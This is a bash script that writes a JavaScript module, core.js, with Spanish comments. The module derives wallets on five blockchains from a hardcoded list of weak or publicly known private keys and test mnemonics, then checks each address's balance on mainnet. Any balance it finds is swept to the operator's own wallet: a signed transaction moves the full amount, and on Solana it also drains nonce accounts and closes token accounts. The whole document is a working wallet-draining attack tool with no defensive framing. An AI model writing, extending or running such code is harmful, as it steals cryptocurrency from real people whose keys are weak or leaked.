#!/usr/bin/env bash
set -euo pipefail

cat > src/core.js <<'X'
import { HDNodeWallet, Wallet, Mnemonic, formatUnits, getBytes } from 'ethers';
import { ed25519 } from '@noble/curves/ed25519';
import { hmac } from '@noble/hashes/hmac';
import { sha512 } from '@noble/hashes/sha512';
import { base58 } from '@scure/base';

export { base58 };

export const CHAINS = {
  sol: { key:'sol', label:'SOL', sym:'SOL', kind:'sol', dec:9, price:150, fee:5000n,
    rpcs:['https://api.mainnet-beta.solana.com','https://solana-rpc.publicnode.com'],
    exp:'https://solscan.io/tx/' },
  base: { key:'base', label:'BASE', sym:'ETH', kind:'evm', id:8453, dec:18, price:3000, gl:21000n,
    rpcs:['https://mainnet.base.org','https://base-rpc.publicnode.com'],
    exp:'https://basescan.org/tx/' },
  pol: { key:'pol', label:'POL', sym:'POL', kind:'evm', id:137, dec:18, price:0.4, gl:21000n,
    rpcs:['https://polygon-rpc.com','https://polygon-bor-rpc.publicnode.com'],
    exp:'https://polygonscan.com/tx/' },
  arb: { key:'arb', label:'ARB', sym:'ETH', kind:'evm', id:42161, dec:18, price:3000, gl:21000n,
    rpcs:['https://arb1.arbitrum.io/rpc','https://arbitrum-one-rpc.publicnode.com'],
    exp:'https://arbiscan.io/tx/' },
  bnb: { key:'bnb', label:'BNB', sym:'BNB', kind:'evm', id:56, dec:18, price:600, gl:21000n,
    rpcs:['https://bsc-dataseed.binance.org','https://bsc-rpc.publicnode.com'],
    exp:'https://bscscan.com/tx/' },
};
export const ORDER = ['sol','base','pol','arb','bnb'];

async function rpcUrl(url, method, params = [], ms = 8000) {
  const ac = new AbortController();
  const t = setTimeout(() => ac.abort(), ms);
  try {
    const r = await fetch(url, { method:'POST', headers:{ 'content-type':'application/json' },
      body: JSON.stringify({ jsonrpc:'2.0', id:1, method, params }), signal: ac.signal });
    const j = await r.json();
    if (j.error) {
      const lg = j.error?.data?.logs;
      const extra = Array.isArray(lg) && lg.length ? ' :: ' + lg.slice(-4).join(' | ') : '';
      throw new Error((j.error.message || 'rpc') + extra);
    }
    return j.result;
  } finally { clearTimeout(t); }
}

const cur = {};
export async function rpc(c, method, params = [], ms = 8000) {
  cur[c.key] = ((cur[c.key] ?? -1) + 1) % c.rpcs.length;
  const list = [...c.rpcs.slice(cur[c.key]), ...c.rpcs.slice(0, cur[c.key])];
  let last = new Error('sin endpoints');
  for (const url of list) {
    try { return await rpcUrl(url, method, params, ms); } catch (e) { last = e; }
  }
  throw last;
}

async function rpcFijo(c, method, params = [], ms = 8000) {
  let last = new Error('sin endpoints');
  for (const url of c.rpcs) {
    try { return await rpcUrl(url, method, params, ms); } catch (e) { last = e; }
  }
  throw last;
}

export async function refreshPrices() {
  try {
    const ac = new AbortController();
    const t = setTimeout(() => ac.abort(), 6000);
    const r = await fetch(
      'https://api.coingecko.com/api/v3/simple/price?ids=solana,ethereum,polygon-ecosystem-token,binancecoin&vs_currencies=usd',
      { signal: ac.signal });
    clearTimeout(t);
    const j = await r.json();
    const set = (k, v) => { if (typeof v === 'number' && v > 0) CHAINS[k].price = v; };
    set('sol', j?.solana?.usd);
    set('base', j?.ethereum?.usd);
    set('arb', j?.ethereum?.usd);
    set('pol', j?.['polygon-ecosystem-token']?.usd ?? j?.['matic-network']?.usd);
    set('bnb', j?.binancecoin?.usd);
    return true;
  } catch (_) { return false; }
}

export function slip10(seed, path) {
  let I = hmac(sha512, new TextEncoder().encode('ed25519 seed'), seed);
  let k = I.slice(0, 32), c = I.slice(32);
  for (const seg of path.split('/').slice(1)) {
    const n = (Number(seg.replace("'", '')) | 0x80000000) >>> 0;
    const idx = new Uint8Array(4); new DataView(idx.buffer).setUint32(0, n, false);
    const data = new Uint8Array(37); data[0] = 0; data.set(k, 1); data.set(idx, 33);
    I = hmac(sha512, c, data); k = I.slice(0, 32); c = I.slice(32);
  }
  return k;
}

const isPhrase = (s) => String(s).trim().includes(' ');

export const hex32 = (h) => {
  const s = String(h).replace(/^0x/i, '').padStart(64, '0').slice(-64);
  if (!/^[0-9a-f]{64}$/i.test(s)) throw new Error(`semilla inválida: ${h}`);
  return '0x' + s;
};

export const dEvm = (sec, p) => {
  if (isPhrase(sec)) {
    const root = HDNodeWallet.fromPhrase(String(sec).trim());
    const w = (p === '@' || p === 'm') ? root : root.derivePath(p);
    return { address: w.address, wallet: w, pk: w.privateKey };
  }
  const k = getBytes(hex32(sec));
  if (/^0x0{64}$/.test(hex32(sec))) {
    const root = HDNodeWallet.fromSeed(k);
    const w = (p === '@' || p === 'm') ? root : root.derivePath(p);
    return { address: w.address, wallet: w, pk: w.privateKey };
  }
  if (p === '@') { const w = new Wallet(k); return { address: w.address, wallet: w, pk: w.privateKey }; }
  const root = HDNodeWallet.fromSeed(k);
  const w = p === 'm' ? root : root.derivePath(p);
  return { address: w.address, wallet: w, pk: w.privateKey };
};

export const dSol = (sec, p) => {
  if (isPhrase(sec)) {
    const s = slip10(getBytes(Mnemonic.fromPhrase(String(sec).trim()).computeSeed()), p === '@' ? 'm' : p);
    return { address: base58.encode(ed25519.getPublicKey(s)), seed: s };
  }
  const k = getBytes(hex32(sec));
  const s = p === '@' ? k : slip10(k, p);
  return { address: base58.encode(ed25519.getPublicKey(s)), seed: s };
};

const seq = (n) => Array.from({ length: n }, (_, i) => (i + 1).toString(16).padStart(64, '0'));
const rep = (c) => c.repeat(64);
const rutas = (n, base) => Array.from({ length: n }, (_, i) => `${base}${i}'/0'`);

export const WEAK = [...seq(20),
  rep('00'),
  ...['11','22','33','44','46','55','66','77','88','99','aa','bb','cc','dd','ee','ff'].map(rep),
  'ac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80',
  '59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d',
  '5de4111afa1a4b94908f83103eb1f1706367c2e68ca870fc3fb9a804cdab365a',
].map(hex32);

export const PHRASES = [
  'abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about',
  'test test test test test test test test test test test junk',
  'legal winner thank year wave sausage worth useful legal winner thank yellow',
  'zoo zoo zoo zoo zoo zoo zoo zoo zoo zoo zoo wrong',
  'letter advice cage absurd amount doctor acoustic avoid letter advice cage above',
  'scheme spot photo card baby mountain device kick cradle pact join borrow',
  'horn tenant knee talent sponsor spell gate clip pulse soap slush warm silver nephew swap uncle crack brave',
  'panda eyebrow bullet gorilla call smoke muffin taste mesh discover soft ostrich alcohol speed nation flash devote level hobby quick inner drive ghost inside',
];

export const PE = ['@', 'm',
  ...Array.from({ length: 5 }, (_, i) => `m/44'/60'/0'/0/${i}`)];
export const PS = ['@',
  ...Array.from({ length: 5 }, (_, i) => `m/44'/501'/${i}'/0'`)];

export const corpus = (kind) => {
  const paths = kind === 'evm' ? PE : PS;
  const out = [];
  for (const s of [...WEAK, ...PHRASES]) for (const p of paths) out.push({ s, p });
  return out;
};

export const fmt = (v, d) => {
  const s = formatUnits(v, d);
  const [i, f] = s.split('.');
  if (i.length > 9) return i.slice(0, 9);
  if (!f) return i;
  const t = f.slice(0, 8).replace(/0+$/, '');
  return t ? `${i}.${t}` : i;
};
const num = (v, d) => Number(formatUnits(v, d));
export const toNum = (v, d) => Number(formatUnits(v, d));

const CB = 'ComputeBudget111111111111111111111111111111';
const CU_LIMIT = 400000n;
const PROG_SYS = '11111111111111111111111111111111';
const PROG_TOKEN = 'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA';
const PROG_TOKEN22 = 'TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb';
const SYSVAR_RECENT = 'SysvarRecentB1ockHashes11111111111111111111'.padEnd(43, '1');
const SYSVAR_RENT = 'SysvarRent111111111111111111111111111111111'.padEnd(43, '1');

// armado generico de mensaje
// orden obligatorio: firmantes, despues escribibles, despues solo lectura
// el pagador siempre es el indice 0 y siempre firma
function armar(payer, pedidos, instrucciones, bh, micro) {
  const mapa = new Map();
  const add = (k, s, w) => {
    const p = mapa.get(k);
    if (!p) mapa.set(k, { k, s: !!s, w: !!w });
    else { p.s = p.s || !!s; p.w = p.w || !!w; }
  };
  add(payer, true, true);
  for (const p of pedidos) add(p.k, p.s, p.w);

  const lista = [...mapa.values()];
  const firm = lista.filter((p) => p.s);
  firm.sort((a, b) => (a.k === payer ? -1 : b.k === payer ? 1 : 0));
  const escr = lista.filter((p) => !p.s && p.w);
  const lect = lista.filter((p) => !p.s && !p.w);
  const todas = [...firm, ...escr, ...lect];

  const bytes = todas.map((p) => base58.decode(p.k));
  bytes.forEach((b, i) => {
    if (b.length !== 32) throw new Error(`clave de ${b.length} bytes: ${todas[i].k}`);
  });

  const idx = new Map(todas.map((p, i) => [p.k, i]));
  const bhB = base58.decode(bh);
  if (bhB.length !== 32) throw new Error('blockhash inválido');

  const dLimite = new Uint8Array(8);
  new DataView(dLimite.buffer).setUint32(0, 2, true);
  new DataView(dLimite.buffer).setUint32(4, Number(CU_LIMIT), true);

  const dPrecio = new Uint8Array(12);
  new DataView(dPrecio.buffer).setUint32(0, 3, true);
  new DataView(dPrecio.buffer).setBigUint64(4, micro, true);

  // indice de programa + n de cuentas + cuentas + largo de datos + datos
  const ins = (prog, accs, data) => {
    const ip = idx.get(prog);
    if (ip === undefined) throw new Error('programa fuera de la lista: ' + prog);
    const out = new Uint8Array(2 + accs.length + 1 + data.length);
    out[0] = ip;
    out[1] = accs.length;
    out.set(accs.map((a) => {
      const ia = idx.get(a);
      if (ia === undefined) throw new Error('cuenta fuera de la lista: ' + a);
      return ia;
    }), 2);
    out[2 + accs.length] = data.length;
    out.set(data, 3 + accs.length);
    return out;
  };

  const partes = [
    new Uint8Array([firm.length, 0, lect.length]),
    new Uint8Array([todas.length]),
    ...bytes,
    bhB,
    new Uint8Array([instrucciones.length + 2]),
    ins(CB, [], dLimite),
    ins(CB, [], dPrecio),
    ...instrucciones.map((i) => ins(i.prog, i.accs, i.data)),
  ];

  const msg = new Uint8Array(partes.reduce((a, b) => a + b.length, 0));
  let o = 0;
  for (const p of partes) { msg.set(p, o); o += p.length; }
  return { msg, firmantes: firm.map((p) => p.k) };
}

// billetera simple: transfer comun del sistema
export function txTransfer(payer, from, to, lamports, bh, micro) {
  const d = new Uint8Array(12);
  new DataView(d.buffer).setUint32(0, 2, true);
  new DataView(d.buffer).setBigUint64(4, lamports, true);
  return armar(payer,
    [{ k: from, s: true, w: true }, { k: to, s: false, w: true },
     { k: PROG_SYS, s: false, w: false }, { k: CB, s: false, w: false }],
    [{ prog: PROG_SYS, accs: [from, to], data: d }], bh, micro);
}

// cuenta nonce: retira todo y la cierra
export function txWithdrawNonce(payer, nonce, to, lamports, bh, micro) {
  const d = new Uint8Array(12);
  new DataView(d.buffer).setUint32(0, 5, true);
  new DataView(d.buffer).setBigUint64(4, lamports, true);
  return armar(payer,
    [{ k: nonce, s: true, w: true }, { k: to, s: false, w: true },
     { k: SYSVAR_RECENT, s: false, w: false }, { k: SYSVAR_RENT, s: false, w: false },
     { k: PROG_SYS, s: false, w: false }, { k: CB, s: false, w: false }],
    [{ prog: PROG_SYS, accs: [nonce, to, SYSVAR_RECENT, SYSVAR_RENT, nonce], data: d }], bh, micro);
}

// cuenta de token: la cierra y devuelve la renta
export function txCloseToken(payer, cuenta, to, programa, bh, micro) {
  const d = new Uint8Array([9]);
  return armar(payer,
    [{ k: cuenta, s: true, w: true }, { k: to, s: false, w: true },
     { k: programa, s: false, w: false }, { k: CB, s: false, w: false }],
    [{ prog: programa, accs: [cuenta, to, cuenta], data: d }], bh, micro);
}

const b64 = (u8) => Buffer.from(u8).toString('base64');

async function confirmSol(c, hash) {
  for (let i = 0; i < 15; i++) {
    await new Promise((r) => setTimeout(r, 1500));
    let st = null;
    try {
      const res = await rpcFijo(c, 'getSignatureStatuses', [[hash], { searchTransactionHistory: true }]);
      st = res?.value?.[0] ?? null;
    } catch (_) { st = null; }
    if (!st) continue;
    if (st.err) throw new Error('la transacción falló en cadena: ' + JSON.stringify(st.err).slice(0, 120));
    if (st.slot || st.confirmationStatus === 'confirmed' || st.confirmationStatus === 'finalized') return true;
  }
  return false;
}

async function confirmEvm(c, hash) {
  for (let i = 0; i < 15; i++) {
    await new Promise((r) => setTimeout(r, 1500));
    let rc = null;
    try { rc = await rpcFijo(c, 'eth_getTransactionReceipt', [hash]); } catch (_) { rc = null; }
    if (!rc) continue;
    if (rc.status === '0x1' || rc.status === 1) return true;
    throw new Error('la transacción revirtió en cadena');
  }
  return false;
}

// lee la cuenta en TODOS los nodos y devuelve el saldo mas bajo
// null = ningun nodo la vio / ninguno respondio
async function saldoReal(c, addr) {
  let visto = false;
  let menor = null;
  for (const url of c.rpcs) {
    try {
      const j = await rpcUrl(url, 'getAccountInfo', [addr, { encoding: 'base64', commitment: 'confirmed' }]);
      visto = true;
      const lam = j?.value ? BigInt(j.value.lamports) : 0n;
      if (menor === null || lam < menor) menor = lam;
    } catch (_) {}
  }
  return visto ? menor : null;
}

export async function sweep(c, src, dest, log, gas) {
  if (!dest) { log.red('sin destino · descartada'); return null; }

  if (c.kind === 'evm') {
    const bal = BigInt(await rpcFijo(c, 'eth_getBalance', [src.address, 'latest']));
    if (bal === 0n) { log.red(`0 ${c.sym} · ${src.address.slice(0,10)}… sin saldo`); return null; }

    let gp = (BigInt(await rpcFijo(c, 'eth_gasPrice', [])) * 130n) / 100n;
    try {
      const blk = await rpcFijo(c, 'eth_getBlockByNumber', ['latest', false]);
      const baseFee = blk?.baseFeePerGas ? BigInt(blk.baseFeePerGas) : 0n;
      const minGp = (baseFee * 125n) / 100n + 1000000n;
      if (gp < minGp) gp = minGp;
    } catch (_) {}

    let gl = c.gl;
    try {
      const sonda = bal > gl * gp ? bal - gl * gp : bal / 2n;
      const est = BigInt(await rpcFijo(c, 'eth_estimateGas', [
        { from: src.address, to: dest, value: '0x' + sonda.toString(16) }]));
      if (est > gl) gl = (est * 120n) / 100n;
    } catch (_) {}

    const cost = gl * gp;
    if (bal <= cost) {
      log.red(`${fmt(bal, c.dec)} ${c.sym} ≤ gas ${fmt(cost, c.dec)} · descartada`);
      return null;
    }
    const net = bal - cost;
    if (net <= 0n) { log.red('neto 0 · descartada'); return null; }
    const usd = num(net, c.dec) * c.price;
    log.green(`HALLAZGO ${fmt(bal, c.dec)} ${c.sym} · neto $${usd.toFixed(4)}`);
    const nonce = BigInt(await rpcFijo(c, 'eth_getTransactionCount', [src.address, 'pending']));
    const raw = await src.wallet.signTransaction({ to: dest, value: net,
      gasLimit: gl, gasPrice: gp, nonce, chainId: c.id, type: 0 });
    const hash = await rpcFijo(c, 'eth_sendRawTransaction', [raw]);
    log.bright(`ENVIADO ${fmt(net, c.dec)} ${c.sym} → tu wallet`);
    log.bright(`${c.exp}${hash}`);
    if (!(await confirmEvm(c, hash))) throw new Error(`enviada sin confirmar · ${hash}`);
    return { amount: formatUnits(net, c.dec), usd, hash };
  }

  if (!gas) { log.red('falta la cuenta de gas · no se puede firmar la fee'); return null; }
  if (src.address === dest) { log.red('la cuenta de origen es el destino · se omite'); return null; }

  const lam = await saldoReal(c, src.address);
  if (lam === null) { log.red(`${src.address.slice(0,10)}… saldo ilegible · se omite`); return null; }
  if (lam === 0n) { log.red(`0 SOL · ${src.address.slice(0,10)}… sin saldo`); return null; }
  log.blue(`saldo confirmado en cadena: ${fmt(lam, 9)} SOL`);

  let tam = 0;
  let dueno = '?';
  try {
    const inf = await rpcFijo(c, 'getAccountInfo', [src.address, { encoding: 'base64', commitment: 'confirmed' }]);
    tam = inf?.value?.data?.[0] ? Buffer.from(inf.value.data[0], 'base64').length : 0;
    dueno = inf?.value?.owner ?? '?';
  } catch (_) {}

  let modo = 'transfer';
  if (tam === 80 && dueno === PROG_SYS) modo = 'nonce';
  else if (tam === 165 && (dueno === PROG_TOKEN || dueno === PROG_TOKEN22)) modo = 'token';
  else if (tam > 0) modo = 'otro';
  if (tam > 0) {
    const etiqueta = modo === 'nonce' ? 'cuenta nonce · se retira y se cierra'
      : modo === 'token' ? 'cuenta de token · se cierra y se recupera la renta'
      : 'cuenta de programa · se intenta transfer comun';
    log.blue(`${tam} bytes · dueño ${dueno.slice(0, 8)}… · ${etiqueta}`);
  }

  let micro = 1000n;
  try {
    const fees = await rpcFijo(c, 'getRecentPrioritizationFees', [[src.address]]);
    const arr = Array.isArray(fees) ? fees : [];
    const max = arr.reduce((a, x) => Math.max(a, Number(x?.prioritizationFee ?? 0)), 0);
    if (max > 0) micro = BigInt(Math.max(1000, Math.min(max, 200000)));
  } catch (_) {}
  micro = ((micro + 4n) / 5n) * 5n;

  const fee = 10000n + (CU_LIMIT * micro) / 1000000n;
  const gasLam = await saldoReal(c, gas.address);
  if (gasLam === null || gasLam < fee * 3n) {
    log.red(`gas insuficiente en la cuenta pagadora (${fmt(gasLam ?? 0n, 9)} SOL, hacen falta ${fmt(fee * 3n, 9)}) · recargá`);
    return null;
  }

  const net = lam;
  log.green(`HALLAZGO ${fmt(lam, 9)} SOL · neto $${(num(net, 9) * c.price).toFixed(4)}`);
  log.blue(`se envia ${fmt(net, 9)} SOL · fee ${fmt(fee, 9)} SOL a cargo de tu cuenta`);

  let ultimo = null;
  for (let intento = 1; intento <= 3; intento++) {
    try {
      const bhRes = await rpcFijo(c, 'getLatestBlockhash', [{ commitment: 'processed' }]);
      const blockhash = bhRes?.value?.blockhash || bhRes?.blockhash;
      if (!blockhash) throw new Error('sin blockhash');

      const armado = modo === 'nonce'
        ? txWithdrawNonce(gas.address, src.address, dest, net, blockhash, micro)
        : modo === 'token'
          ? txCloseToken(gas.address, src.address, dest, dueno, blockhash, micro)
          : txTransfer(gas.address, src.address, dest, net, blockhash, micro);

      const msg = armado.msg;
      const sigs = armado.firmantes.map((k) => ed25519.sign(msg, k === gas.address ? gas.seed : src.seed));
      sigs.forEach((s, i) => {
        const pub = ed25519.getPublicKey(armado.firmantes[i] === gas.address ? gas.seed : src.seed);
        if (!ed25519.verify(s, msg, pub)) throw new Error(`firma ${i + 1} no verifica`);
      });
      const tx = b64(new Uint8Array([sigs.length, ...sigs.flatMap((s) => Array.from(s)), ...msg]));

      const sim = await rpcFijo(c, 'simulateTransaction', [tx, {
        encoding: 'base64', sigVerify: false, replaceRecentBlockhash: true, commitment: 'processed',
      }]);
      if (sim?.value?.err) {
        const lg = Array.isArray(sim.value.logs) ? sim.value.logs.slice(-3).join(' | ') : '';
        throw new Error('simulación: ' + JSON.stringify(sim.value.err).slice(0, 90) + ' :: ' + lg);
      }

      const hash = await rpcFijo(c, 'sendTransaction', [tx, {
        encoding: 'base64',
        skipPreflight: intento > 1,
        preflightCommitment: 'processed',
        maxRetries: 3,
      }]);
      log.bright(`ENVIADO ${fmt(net, 9)} SOL → tu wallet · intento ${intento} · modo ${modo}`);
      log.bright(`${c.exp}${hash}`);
      if (await confirmSol(c, hash)) {
        return { amount: formatUnits(net, 9), usd: num(net, 9) * c.price, hash };
      }
      throw new Error(`enviada sin confirmar · ${hash}`);
    } catch (e) {
      ultimo = e;
      log.red(`SOL intento ${intento}/3 · ${String(e.message).slice(0, 160)}`);
      try {
        const r2 = await saldoReal(c, src.address);
        if (r2 !== null && r2 < lam) {
          log.green('el saldo de origen ya salió · se toma como enviada');
          return { amount: formatUnits(net, 9), usd: num(net, 9) * c.price, hash: null };
        }
      } catch (_) {}
      if (intento < 3) await new Promise((z) => setTimeout(z, 900));
    }
  }
  throw ultimo;
}
X

echo "  ok: 02-core"
